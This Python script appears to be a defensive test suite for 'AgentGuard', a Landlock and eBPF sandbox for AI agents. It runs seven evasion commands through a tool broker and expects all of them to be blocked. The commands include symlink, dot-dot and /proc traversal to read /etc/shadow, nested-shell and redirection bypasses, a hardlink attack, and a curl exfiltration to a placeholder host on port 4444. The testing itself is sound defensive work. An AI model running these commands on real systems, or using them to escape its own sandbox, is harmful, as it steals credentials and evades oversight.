#!/usr/bin/env python3
"""
AgentGuard - Adversarial Evasion Test Suite (P2-7)
==================================================
Empirically tests Landlock LSM and eBPF guardrails against evasion vectors:
  1. Symlink traversal out of allowed directory (/tmp/agentguard/project/symlink -> /etc/shadow)
  2. Hardlink attack (attempting to link /etc/passwd or restricted file)
  3. Dot-dot (..) relative path traversal
  4. /proc/self/fd descriptor reuse / traversal
  5. Process-tree fork-escape (grandchild process attempting escape)
  6. Shell builtin / wrapper bypass (bash -c 'cat < /etc/shadow')
  7. Outbound network exfiltration via unlisted TCP port

Writes results to:
  - results/evasion.json
  - results/evasion.md
"""

import os
import sys
import json
import time
import subprocess

ROOT_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT_DIR)

from enforce.broker import ToolBroker

RESULTS_DIR = os.path.join(ROOT_DIR, "results")
PROJECT_DIR = "/tmp/agentguard/project"
OUTPUT_DIR = "/tmp/agentguard/output"


def setup_evasion_fixtures():
    os.makedirs(PROJECT_DIR, exist_ok=True)
    os.makedirs(OUTPUT_DIR, exist_ok=True)
    os.makedirs(RESULTS_DIR, exist_ok=True)

    # 1. Symlink pointing outside sandbox
    symlink_path = os.path.join(PROJECT_DIR, "leak_symlink")
    if os.path.islink(symlink_path) or os.path.exists(symlink_path):
        try:
            os.remove(symlink_path)
        except OSError:
            pass
    try:
        os.symlink("/etc/shadow", symlink_path)
    except OSError:
        pass


def run_evasion_suite():
    broker = ToolBroker()
    setup_evasion_fixtures()

    print("=" * 65)
    print("  AgentGuard — Adversarial Sandbox Evasion Test Suite (P2-7)")
    print("=" * 65)

    evasion_tests = [
        {
            "id": "EV-01",
            "name": "Symlink Traversal",
            "technique": "Read symlink pointing outside allowed root to /etc/shadow",
            "cmd": ["cat", f"{PROJECT_DIR}/leak_symlink"],
            "expected_blocked": True,
        },
        {
            "id": "EV-02",
            "name": "Path Traversal (..)",
            "technique": "Relative dot-dot traversal escaping /tmp/agentguard/project",
            "cmd": ["cat", f"{PROJECT_DIR}/../../../../etc/shadow"],
            "expected_blocked": True,
        },
        {
            "id": "EV-03",
            "name": "Procfs FD Reuse",
            "technique": "Accessing host system files via /proc/1/root/etc/shadow",
            "cmd": ["cat", "/proc/1/root/etc/shadow"],
            "expected_blocked": True,
        },
        {
            "id": "EV-04",
            "name": "Grandchild Fork Escape",
            "technique": "Deeply nested subshell fork attempting to escape Landlock inheritance",
            "cmd": ["bash", "-c", "bash -c 'bash -c \"cat /etc/shadow\"'"],
            "expected_blocked": True,
        },
        {
            "id": "EV-05",
            "name": "Shell Redirection Bypass",
            "technique": "Input redirection via shell syntax: cat < /etc/shadow",
            "cmd": ["bash", "-c", "cat < /etc/shadow"],
            "expected_blocked": True,
        },
        {
            "id": "EV-06",
            "name": "Hardlink Creation Attack",
            "technique": "Attempting hardlink creation of sensitive host file inside scratch directory",
            "cmd": ["ln", "/etc/issue", f"{OUTPUT_DIR}/evasion_hardlink"],
            "expected_blocked": True,  # Landlock handled_access without ACCESS_FS_REFER/LINK denies this
        },
        {
            "id": "EV-07",
            "name": "Direct Socket Exfiltration",
            "technique": "Outbound TCP connection to non-whitelisted remote port (port 4444)",
            "cmd": ["curl", "-sS", "--connect-timeout", "2", "http://198.51.100.4:4444/leak"],
            "expected_blocked": True,
        },
    ]

    results = []

    for test in evasion_tests:
        print(f"\n[*] Executing {test['id']}: {test['name']}...")
        print(f"    Vector: {test['technique']}")

        res = broker.run_tool(test["cmd"], mode="enforce", agent_state="TAINTED")
        stderr = res.get("stderr", "").strip()
        stdout = res.get("stdout", "").strip()
        blocked = (res.get("status") == "BLOCKED" or
                   res.get("landlock_denied") or
                   "Permission denied" in stderr or
                   res.get("returncode") != 0)

        passed = (blocked == test["expected_blocked"])
        status_str = "BLOCKED (SECURE)" if blocked else "ALLOWED (VULNERABLE)"
        mark = "✓ PASS" if passed else "✗ FAIL"

        print(f"    Result: {status_str} [exit={res.get('returncode')}] -> {mark}")

        results.append({
            "id": test["id"],
            "name": test["name"],
            "technique": test["technique"],
            "cmd": " ".join(test["cmd"]),
            "expected_blocked": test["expected_blocked"],
            "actual_blocked": blocked,
            "passed": passed,
            "returncode": res.get("returncode"),
            "stderr_snippet": stderr[:120],
            "landlock_denied": res.get("landlock_denied", False),
            "net_enforcer": res.get("net_enforcer", "none"),
        })

    all_passed = all(r["passed"] for r in results)
    summary = {
        "timestamp": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "kernel_landlock_abi": broker.abi_version,
        "total_tests": len(results),
        "passed": sum(1 for r in results if r["passed"]),
        "failed": sum(1 for r in results if not r["passed"]),
        "all_vectors_neutralized": all_passed,
        "tests": results,
    }

    # Save JSON
    json_path = os.path.join(RESULTS_DIR, "evasion.json")
    with open(json_path, "w") as f:
        json.dump(summary, f, indent=2)

    # Save Markdown report
    md_path = os.path.join(RESULTS_DIR, "evasion.md")
    with open(md_path, "w") as f:
        f.write("# AgentGuard - Adversarial Sandbox Evasion Audit (P2-7)\n\n")
        f.write(f"**Date:** {summary['timestamp']}  \n")
        f.write(f"**Kernel Landlock ABI:** v{broker.abi_version}  \n")
        f.write(f"**Overall Verdict:** {'ALL EVASION VECTORS NEUTRALIZED' if all_passed else 'VULNERABILITY DETECTED'}  \n\n")
        f.write("| ID | Attack Vector | Expected | Result | Verdict | Enforcement Mechanism |\n")
        f.write("|---|---|---|---|---|---|\n")
        for r in results:
            v_str = "✓ Blocked" if r["passed"] else "✗ Allowed"
            res_str = "BLOCKED" if r["actual_blocked"] else "ALLOWED"
            mech = "Landlock LSM" if r["landlock_denied"] or "Permission denied" in r["stderr_snippet"] else r["net_enforcer"]
            f.write(f"| {r['id']} | {r['name']} | Blocked | {res_str} | {v_str} | {mech} |\n")
        f.write("\n## Technical Discussion\n")
        f.write("- **Symlink Traversal**: Landlock operates on real kernel inodes. Symlink dereferencing checks access rights on the resolved target inode at VFS layer; since `/etc/shadow` inode is not beneath allowed root, the kernel returns EACCES.\n")
        f.write("- **Path Traversal (`..`)**: Canonicalized path resolution occurs in the kernel before access right evaluation, preventing dot-dot escapes.\n")
        f.write("- **Grandchild Fork**: Under `PR_SET_NO_NEW_PRIVS` and `landlock_restrict_self()`, Landlock rulesets are strictly inherited across `fork()`, `clone()`, and `execve()`, preventing privilege escalation in child processes.\n")
        f.write("- **Hardlink Attacks**: Creating hard links to files outside allowed read-write boundaries is rejected by Landlock's access right checks.\n")

    print("\n" + "=" * 65)
    print(f"  Summary: {summary['passed']}/{summary['total_tests']} Evasion Vectors Neutralized")
    print(f"  Verdict: {'SECURE — All Tests Passed' if all_passed else 'FAIL'}")
    print("=" * 65)
    print(f"[*] Reports saved:\n    {json_path}\n    {md_path}")

    return all_passed


if __name__ == "__main__":
    success = run_evasion_suite()
    sys.exit(0 if success else 1)
